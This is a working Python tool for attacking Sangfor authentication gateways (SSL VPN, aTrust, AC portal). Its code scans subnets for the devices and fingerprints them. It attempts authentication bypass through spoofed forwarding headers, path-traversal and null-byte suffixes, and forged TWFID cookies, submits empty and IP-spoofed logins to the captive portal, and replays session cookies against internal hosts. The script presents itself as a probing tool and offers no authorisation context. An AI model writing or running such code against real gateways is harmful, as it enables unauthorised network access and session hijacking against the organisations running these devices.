#!/usr/bin/env python3
"""深信服认证网关探测工具。

用于在接入需要认证的网络(SSL VPN / aTrust / AC 上网行为管理)后，
快速确认网关类型、判断当前认证状态、枚举未授权接口并做认证绕过探测。

仅使用 Python 标准库，无需安装依赖。
"""
from __future__ import annotations

import argparse
import concurrent.futures
import ipaddress
import json
import os
import re
import socket
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import asdict, dataclass, field

UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

# 产品关键词，全部小写比对
PRODUCT_KEYWORDS = {
    "SSL VPN (EasyConnect)": [
        "twfid", "login_psw.csp", "easyconnect", "ssl vpn", "深信服", "sangfor ssl",
        "svpn_name", "por/login",
    ],
    "aTrust": ["atrust", "atrust_session", "a trust", "aTrust".lower()],
    "AC 上网行为管理": [
        "ac_portal", "上网行为管理", "上网安全", "sangfor-ac", "aclogin", "portal_login",
    ],
}

PROBE_PATHS = [
    "/",
    "/por/login_psw.csp",
    "/por/login.csp",
    "/por/conf.csp",
    "/por/service.csp",
    "/por/otp.csp",
    "/por/login_psw.csp?anti_replay=1&encrypt=1&auth_type=0",
    "/cgi-bin/get_cookie.cgi",
    "/cgi-bin/login.cgi",
    "/svpn/",
    "/atrust/",
    "/atrust/portal/",
    "/atrust/webauth/service/login",
    "/ac_portal/",
    "/ac_portal/login.php",
    "/portal/",
    "/php/portal.php",
    "/check/",
    "/controller/",
    "/api/v1/auth",
]

BYPASS_HEADERS = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "10.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Remote-Addr": "127.0.0.1"},
    {"Forwarded": "for=127.0.0.1;proto=https"},
    {"X-Forwarded-Host": "127.0.0.1"},
    {"X-Original-URL": "/por/conf.csp"},
    {"X-Rewrite-URL": "/por/conf.csp"},
    {"X-Forwarded-Proto": "https"},
]

BYPASS_SUFFIXES = [
    "/..",
    "/../",
    "/%2e",
    "/%2e%2e/",
    "//",
    "/.",
    "/;",
    "/%00",
    "/%20",
    "/%09",
]

CAPTIVE_PROBES = [
    "http://connect.rom.miui.com/generate_204",
    "http://www.gstatic.com/generate_204",
    "http://captive.apple.com/hotspot-detect.html",
]

AUTH_API_TEMPLATES = [
    {"product": "SSL VPN", "method": "POST", "path": "/por/login_psw.csp",
     "form": {"mitm": "", "svpn_name": "USER", "svpn_password": "PASS", "svpn_realm": "",
              "svpn_input": "", "svpn_rand_code": ""}},
    {"product": "SSL VPN", "method": "GET", "path": "/por/conf.csp"},
    {"product": "SSL VPN", "method": "GET", "path": "/por/login_psw.csp?anti_replay=1&encrypt=1&auth_type=0"},
    {"product": "AC", "method": "POST", "path": "/ac_portal/login.php",
     "form": {"opr": "pwdLogin", "userName": "USER", "pwd": "PASS", "auth_tag": "AUTH_TAG",
              "ipv4": "", "ipv6": "", "isRsa": "0", "captcha": ""}},
    {"product": "aTrust", "method": "POST", "path": "/atrust/webauth/service/login",
     "json": {"username": "USER", "password": "PASS"}},
]


class Color:
    enabled = True

    @classmethod
    def wrap(cls, text: str, code: str) -> str:
        if not cls.enabled:
            return text
        return f"\033[{code}m{text}\033[0m"


def ok(msg: str) -> str:
    return Color.wrap(msg, "32")


def warn(msg: str) -> str:
    return Color.wrap(msg, "33")


def bad(msg: str) -> str:
    return Color.wrap(msg, "31")


def dim(msg: str) -> str:
    return Color.wrap(msg, "2")


def head(msg: str) -> str:
    return Color.wrap(msg, "36;1")


@dataclass
class Resp:
    status: int
    headers: dict
    body: bytes
    error: str = ""
    url: str = ""
    elapsed: float = 0.0

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", "replace")

    @property
    def server(self) -> str:
        return self.headers.get("server", "")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def _lower(headers: dict) -> dict:
    return {str(k).lower(): str(v) for k, v in headers.items()}


def request(url: str, headers: dict | None = None, timeout: float = 6.0,
            method: str = "GET", data: bytes | None = None) -> Resp:
    hdrs = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    if headers:
        hdrs.update(headers)
    opener = urllib.request.build_opener(NoRedirect(), urllib.request.HTTPSHandler(context=CTX))
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    started = time.time()
    try:
        with opener.open(req, timeout=timeout) as resp:
            body = resp.read(65536)
            return Resp(resp.status, _lower(dict(resp.headers)), body, "", url, time.time() - started)
    except urllib.error.HTTPError as exc:
        body = exc.read(65536) if exc.fp else b""
        return Resp(exc.code, _lower(dict(exc.headers)), body, "", url, time.time() - started)
    except Exception as exc:
        return Resp(0, {}, b"", f"{type(exc).__name__}: {exc}", url, time.time() - started)


def normalize_base(target: str) -> str:
    target = target.strip().rstrip("/")
    if target.startswith("http://") or target.startswith("https://"):
        return target
    for scheme in ("https", "http"):
        if request(f"{scheme}://{target}/", timeout=4).status:
            return f"{scheme}://{target}"
    return f"http://{target}"


def blob_of(resp: Resp) -> str:
    parts = [resp.text, " ".join(f"{k}:{v}" for k, v in resp.headers.items())]
    return " ".join(parts).lower()


def fingerprint(base: str) -> dict:
    pages = {}
    for path in ("/", "/por/login_psw.csp", "/atrust/", "/ac_portal/"):
        pages[path] = request(base + path, timeout=6)
    combined = " ".join(blob_of(r) for r in pages.values())
    scores = {}
    evid = {}
    for product, kws in PRODUCT_KEYWORDS.items():
        hit = [kw for kw in kws if kw.lower() in combined]
        if hit:
            scores[product] = len(hit)
            evid[product] = hit
    ordered = sorted(scores.items(), key=lambda kv: kv[1], reverse=True)
    title = ""
    m = re.search(r"<title[^>]*>(.*?)</title>", pages["/"].text, re.I | re.S)
    if m:
        title = re.sub(r"\s+", " ", m.group(1)).strip()[:120]
    return {
        "base": base,
        "title": title,
        "server": pages["/"].server,
        "root_status": pages["/"].status,
        "root_location": pages["/"].headers.get("location", ""),
        "cookies": [v for k, v in pages["/"].headers.items() if k == "set-cookie"],
        "scores": scores,
        "evidence": evid,
        "products": [p for p, _ in ordered],
        "pages": {p: {"status": r.status, "len": len(r.body)} for p, r in pages.items()},
    }


def auth_state() -> dict:
    results = []
    for url in CAPTIVE_PROBES:
        r = request(url, timeout=5)
        verdict = "unknown"
        if r.error:
            verdict = "unreachable"
        elif r.status == 204:
            verdict = "authenticated"
        elif r.status in (301, 302, 303, 307):
            location = r.headers.get("location", "")
            verdict = "intercepted"
            results.append({"url": url, "status": r.status, "verdict": verdict,
                            "location": location, "hint": "重定向目标通常是认证网关"})
            continue
        elif r.status == 200 and ("success" in r.text.lower() or "captive" in r.text.lower()):
            verdict = "authenticated"
        elif r.status == 200:
            verdict = "maybe_open"
        results.append({"url": url, "status": r.status, "verdict": verdict,
                        "location": r.headers.get("location", ""), "hint": ""})
    return {"results": results}


def discover_gateway() -> str:
    try:
        if sys.platform == "darwin":
            out = subprocess.run(["route", "-n", "get", "default"], capture_output=True,
                                 text=True, timeout=5).stdout
            m = re.search(r"gateway:\s*(\S+)", out)
        else:
            out = subprocess.run(["ip", "route", "show", "default"], capture_output=True,
                                 text=True, timeout=5).stdout
            m = re.search(r"default via (\S+)", out)
        if m:
            return m.group(1)
    except Exception:
        pass
    for url in CAPTIVE_PROBES:
        r = request(url, timeout=4)
        loc = r.headers.get("location", "")
        if loc:
            host = urllib.parse.urlparse(loc).hostname
            if host:
                return host
    return ""


def local_ipv4() -> str:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect(("223.5.5.5", 53))
        return sock.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        sock.close()


def derive_cidr(ip: str) -> str:
    parts = ip.split(".")
    if len(parts) != 4:
        return ""
    return ".".join(parts[:3] + ["0"]) + "/24"


def probe_paths(base: str, workers: int, timeout: float) -> list:
    rows = []

    def job(path):
        r = request(base + path, timeout=timeout)
        return {
            "path": path,
            "status": r.status,
            "len": len(r.body),
            "location": r.headers.get("location", ""),
            "server": r.server,
            "error": r.error,
            "text_head": re.sub(r"\s+", " ", r.text)[:120],
        }

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
        for row in pool.map(job, PROBE_PATHS):
            rows.append(row)
    return rows


def classify_paths(rows: list) -> list:
    interesting = []
    for row in rows:
        status = row["status"]
        if status == 0:
            continue
        if status == 200 and row["len"] > 64:
            interesting.append({**row, "kind": "可读页面"})
        elif status in (401, 403):
            interesting.append({**row, "kind": "需要认证"})
        elif status in (301, 302, 303, 307):
            interesting.append({**row, "kind": "跳转"})
    return interesting


def bypass_probe(base: str, anchor: str, workers: int, timeout: float) -> list:
    anchor = anchor or "/por/conf.csp"
    baseline = request(base + anchor, timeout=timeout)
    findings = []

    def delta(r: Resp, label: str):
        if r.error:
            return
        changed_status = r.status != baseline.status and r.status in (200, 204, 302)
        changed_body = abs(len(r.body) - len(baseline.body)) > 48
        if changed_status or (baseline.status in (401, 403) and r.status == 200):
            findings.append({
                "vector": label,
                "baseline": {"status": baseline.status, "len": len(baseline.body)},
                "result": {"status": r.status, "len": len(r.body)},
                "head": re.sub(r"\s+", " ", r.text)[:160],
            })

    for hh in BYPASS_HEADERS:
        delta(request(base + anchor, headers=hh, timeout=timeout), "header " + list(hh.values())[0] + " @ " + list(hh.keys())[0])

    for suffix in BYPASS_SUFFIXES:
        for candidate in (anchor + suffix, anchor.rstrip("/") + suffix + "/"):
            delta(request(base + candidate, timeout=timeout), "path " + candidate)

    for value in ("1", "admin", "true", "0"):
        delta(request(base + anchor, headers={"Cookie": f"TWFID={value}"}, timeout=timeout), "cookie TWFID=" + value)

    return findings


def replay_cookie(base: str, cookie: str, targets: list, timeout: float) -> list:
    rows = []
    for target in targets:
        before = request(target, timeout=timeout)
        after = request(target, headers={"Cookie": cookie}, timeout=timeout)
        rows.append({
            "target": target,
            "before": {"status": before.status, "len": len(before.body)},
            "after": {"status": after.status, "len": len(after.body)},
            "reusable": after.status in (200, 204) and before.status not in (200, 204),
        })
    return rows


def extract_host(url: str) -> str:
    return urllib.parse.urlparse(url).hostname or ""


def parse_forms(html: str) -> list:
    forms = []
    for block in re.split(r"</form>", html, flags=re.I)[:-1]:
        m = re.search(r"<form[^>]*>", block, re.I)
        if not m:
            continue
        tag = m.group(0)
        action = re.search(r'action\s*=\s*["\']([^"\']*)', tag, re.I)
        method = re.search(r'method\s*=\s*["\']([^"\']*)', tag, re.I)
        fields = []
        for inp in re.finditer(r"<input[^>]*>", block, re.I):
            name = re.search(r'name\s*=\s*["\']([^"\']*)', inp.group(0), re.I)
            value = re.search(r'value\s*=\s*["\']([^"\']*)', inp.group(0), re.I)
            if name:
                fields.append({"name": name.group(1), "value": value.group(1) if value else ""})
        forms.append({
            "action": action.group(1) if action else "",
            "method": (method.group(1) if method else "GET").upper(),
            "fields": fields,
        })
    return forms


def portal_probe(host: str, timeout: float) -> dict:
    local_ip = local_ipv4()
    out = {
        "host": host,
        "local_ip": local_ip,
        "landing": {},
        "forms": [],
        "scripts": [],
        "endpoints": [],
        "empty_login": [],
    }

    root = request(f"http://{host}/", timeout=timeout)
    location = root.headers.get("location", "")
    landing = location or f"http://{host}/"
    page = request(landing, timeout=timeout)
    title = ""
    m = re.search(r"<title[^>]*>(.*?)</title>", page.text, re.I | re.S)
    if m:
        title = re.sub(r"\s+", " ", m.group(1)).strip()[:120]
    out["landing"] = {
        "url": landing,
        "status": page.status,
        "len": len(page.body),
        "title": title,
        "server": page.server,
    }
    out["forms"] = parse_forms(page.text)
    out["scripts"] = re.findall(r'<script[^>]+src\s*=\s*["\']([^"\']+)', page.text, re.I)[:20]

    for path in ("/ac_portal/login.php", "/ac_portal/", "/ac_portal/login",
                 "/captiveportal/", "/php/portal.php", "/portal/"):
        r = request(f"http://{host}{path}", timeout=timeout)
        if r.status and r.status != 404:
            out["endpoints"].append({
                "path": path,
                "status": r.status,
                "len": len(r.body),
                "location": r.headers.get("location", ""),
                "head": re.sub(r"\s+", " ", r.text)[:160],
            })

    form_headers = {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "X-Requested-With": "XMLHttpRequest"}
    cases = [
        ("空凭证", {"opr": "pwdLogin", "userName": "", "pwd": "", "auth_tag": "",
                    "ipv4": local_ip, "ipv6": "", "isRsa": "0", "captcha": ""}),
        ("缺 auth_tag", {"opr": "pwdLogin", "userName": "probe", "pwd": "probe",
                         "ipv4": local_ip, "ipv6": "", "isRsa": "0"}),
        ("伪造 ipv4", {"opr": "pwdLogin", "userName": "probe", "pwd": "probe",
                       "auth_tag": "", "ipv4": "10.0.0.1", "ipv6": "", "isRsa": "0"}),
    ]
    for label, payload in cases:
        body = urllib.parse.urlencode(payload).encode()
        r = request(f"http://{host}/ac_portal/login.php", method="POST", data=body,
                    headers=form_headers, timeout=timeout)
        out["empty_login"].append({
            "case": label,
            "status": r.status,
            "len": len(r.body),
            "head": re.sub(r"\s+", " ", r.text)[:300],
        })
    return out


def scan_cidr(cidr: str, workers: int, timeout: float) -> list:
    try:
        net = ipaddress.ip_network(cidr, strict=False)
    except ValueError:
        return []
    hosts = [str(h) for h in net.hosts()][:4096]
    found = []
    lock = __import__("threading").Lock()

    def probe(ip):
        for scheme in ("https", "http"):
            r = request(f"{scheme}://{ip}/", timeout=timeout)
            if not r.status or r.status >= 500:
                continue
            blob = blob_of(r)
            score = sum(1 for kws in PRODUCT_KEYWORDS.values() for kw in kws if kw.lower() in blob)
            if score >= 2:
                with lock:
                    found.append({"ip": ip, "scheme": scheme, "status": r.status,
                                  "score": score, "server": r.server})
                return

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
        list(pool.map(probe, hosts))
    return sorted(found, key=lambda x: x["ip"])


def print_report(result: dict) -> None:
    fp = result.get("fingerprint", {})
    if fp:
        print(head("== 指纹 =="))
        print(f"  目标      : {fp.get('base', '')}")
        print(f"  标题      : {fp.get('title', '') or '(空)'}")
        print(f"  Server    : {fp.get('server', '') or '(空)'}")
        products = fp.get("products") or []
        if products:
            print(f"  命中产品  : {ok(', '.join(products))}")
            for name in products:
                print(f"    证据    : {name} -> {', '.join(fp['evidence'].get(name, []))}")
        else:
            print(f"  命中产品  : {warn('未识别到深信服特征')}")

    st = result.get("auth_state", {})
    if st:
        print(head("\n== 当前认证状态 =="))
        for row in st.get("results", []):
            tag = {"authenticated": ok("已认证"), "intercepted": bad("被拦截"),
                   "unreachable": warn("不可达"), "maybe_open": warn("可能已放行")}.get(row["verdict"], row["verdict"])
            line = f"  {row['url']} -> {row['status']} {tag}"
            if row.get("location"):
                line += f"  重定向: {row['location']}"
            print(line)

    paths = result.get("paths", [])
    if paths:
        print(head("\n== 路径探测 =="))
        for row in paths:
            if row["status"] == 0:
                continue
            print(f"  {row['status']:>3}  {row['len']:>6}  {row['kind']:<8} {row['path']}"
                  + (f"  -> {row['location']}" if row["location"] else ""))

    bypass = result.get("bypass")
    if bypass is not None:
        print(head("\n== 认证绕过探测 =="))
        if not bypass:
            print("  未发现状态差异")
        for item in bypass:
            print(f"  {warn(item['vector'])}  基线 {item['baseline']} -> 结果 {item['result']}")
            if item.get("head"):
                print(f"      {dim(item['head'][:120])}")

    portal = result.get("portal")
    if portal:
        print(head("\n== AC Portal =="))
        land = portal.get("landing", {})
        print(f"  落地页    : {land.get('url', '')}  {land.get('status', '')}  {land.get('title', '')}")
        print(f"  本机 IP   : {portal.get('local_ip', '')}")
        if portal.get("forms"):
            for form in portal["forms"]:
                names = ", ".join(f["name"] for f in form["fields"]) or "(无字段)"
                print(f"  表单      : {form['method']} {form['action']}  字段 {names}")
        if portal.get("scripts"):
            print(f"  脚本      : {', '.join(portal['scripts'][:5])}")
        if portal.get("endpoints"):
            print("  接口      :")
            for row in portal["endpoints"]:
                tail = f"  -> {row['location']}" if row.get("location") else ""
                print(f"    {row['status']:>3}  {row['len']:>6}  {row['path']}{tail}")
        if portal.get("empty_login"):
            print("  登录接口  :")
            for row in portal["empty_login"]:
                print(f"    {row['case']:<12} {row['status']}  {row['head'][:140]}")

    replay = result.get("replay", [])
    if replay:
        print(head("\n== 会话复用 =="))
        for row in replay:
            flag = ok("可复用") if row["reusable"] else dim("不可复用")
            print(f"  {row['target']}  无凭证 {row['before']} -> 带凭证 {row['after']}  {flag}")


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description="深信服认证网关探测工具",
        epilog="""常用组合:
  python3 sangfor_probe.py --auto            自动找网关并完整探测
  python3 sangfor_probe.py -t 10.0.0.1       指定网关
  python3 sangfor_probe.py --scan 10.0.0.0/24 网段内找深信服设备
  python3 sangfor_probe.py --status          只看当前是否已认证
  python3 sangfor_probe.py -t GW --cookie 'TWFID=xxx' --internal http://10.1.1.1/ 测试会话复用
  python3 sangfor_probe.py --payloads        打印认证接口请求模板
""")
    parser.add_argument("-t", "--target", help="认证网关地址或 URL")
    parser.add_argument("--scan", metavar="CIDR", help="在网段内搜索深信服设备，如 10.0.0.0/24")
    parser.add_argument("--auto", action="store_true", help="自动发现默认网关并探测")
    parser.add_argument("--status", action="store_true", help="只判断当前认证状态")
    parser.add_argument("--bypass", action="store_true", help="执行认证绕过探测")
    parser.add_argument("--anchor", default="/por/conf.csp", help="绕过探测的基准路径")
    parser.add_argument("--cookie", default="", help="已有会话 Cookie，用于复用测试")
    parser.add_argument("--internal", default="", help="逗号分隔的内网验证地址")
    parser.add_argument("--portal", nargs="?", const="auto", default="", help="探测 AC Portal，省略主机时从重定向自动识别")
    parser.add_argument("--payloads", action="store_true", help="打印认证接口请求模板")
    parser.add_argument("--workers", type=int, default=16)
    parser.add_argument("--timeout", type=float, default=6.0)
    parser.add_argument("--out", default="", help="报告输出目录")
    parser.add_argument("--no-color", action="store_true")
    parser.add_argument("--json", action="store_true", help="仅输出 JSON")
    args, unknown = parser.parse_known_args(argv)
    if unknown:
        print(warn("忽略无法识别的参数（多为复制命令时带上的注释）: " + " ".join(unknown)))

    Color.enabled = not args.no_color and sys.stdout.isatty()

    if args.payloads:
        print(json.dumps(AUTH_API_TEMPLATES, ensure_ascii=False, indent=2))
        return 0

    if args.status:
        result = {"auth_state": auth_state()}
        if args.json:
            print(json.dumps(result, ensure_ascii=False, indent=2))
        else:
            print_report(result)
        return 0

    result: dict = {"started_at": time.strftime("%Y-%m-%d %H:%M:%S")}

    if args.scan:
        print(head(f"扫描 {args.scan} ..."))
        found = scan_cidr(args.scan, args.workers, min(args.timeout, 2.0))
        result["scan"] = found
        if args.json:
            print(json.dumps(result, ensure_ascii=False, indent=2))
        else:
            if found:
                for row in found:
                    print(f"  {ok(row['ip'])}  {row['scheme']}  {row['status']}  {row['server']}")
            else:
                print("  未发现深信服特征设备")
        if not found and not args.target:
            return 0
        if not args.target and found:
            args.target = found[0]["ip"]

    if not args.target and args.auto:
        args.target = discover_gateway()
        if args.target:
            print(head(f"发现默认网关: {args.target}"))
        else:
            ip = local_ipv4()
            print(warn(f"未取到默认网关，本地地址 {ip}，尝试 {derive_cidr(ip)}"))
            found = scan_cidr(derive_cidr(ip), args.workers, 1.5)
            if found:
                args.target = found[0]["ip"]
                print(head(f"发现设备: {args.target}"))

    if not args.target and args.portal == "auto":
        args.auto = True
        args.target = discover_gateway()
        if args.target:
            print(head(f"发现默认网关: {args.target}"))

    if not args.target and not args.portal:
        print(warn("未指定目标。用 -t GW 或 --auto 或 --scan CIDR 或 --portal HOST"))
        parser.print_help()
        return 2

    fp = {}
    base = ""
    if args.target:
        base = normalize_base(args.target)
        print(head(f"探测目标: {base}"))
        fp = fingerprint(base)
        result["fingerprint"] = fp
        rows = classify_paths(probe_paths(base, args.workers, args.timeout))
        result["paths"] = rows

        if args.bypass:
            result["bypass"] = bypass_probe(base, args.anchor, args.workers, args.timeout)

    portal_target = ""
    if args.portal:
        portal_target = args.portal if args.portal != "auto" else extract_host(fp.get("root_location", ""))
    if not portal_target and fp:
        host_in_location = extract_host(fp.get("root_location", ""))
        if host_in_location and host_in_location != extract_host(base):
            portal_target = host_in_location
    if portal_target:
        print(head(f"\n发现认证 Portal: {portal_target}"))
        result["portal"] = portal_probe(portal_target, args.timeout)

    if args.cookie:
        targets = [t.strip() for t in args.internal.split(",") if t.strip()]
        if not targets:
            targets = ["http://" + base.split("://", 1)[1].split("/")[0] + "/"]
        result["replay"] = replay_cookie(base, args.cookie, targets, args.timeout)

    if args.json:
        print(json.dumps(result, ensure_ascii=False, indent=2))
    else:
        print_report(result)

    out_dir = args.out or os.path.join(os.path.dirname(os.path.abspath(__file__)), "sangfor_reports")
    os.makedirs(out_dir, exist_ok=True)
    stamp = time.strftime("%Y%m%d-%H%M%S")
    json_path = os.path.join(out_dir, f"probe-{stamp}.json")
    with open(json_path, "w", encoding="utf-8") as fh:
        json.dump(result, fh, ensure_ascii=False, indent=2)
    print(dim(f"\n报告已写入 {json_path}"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
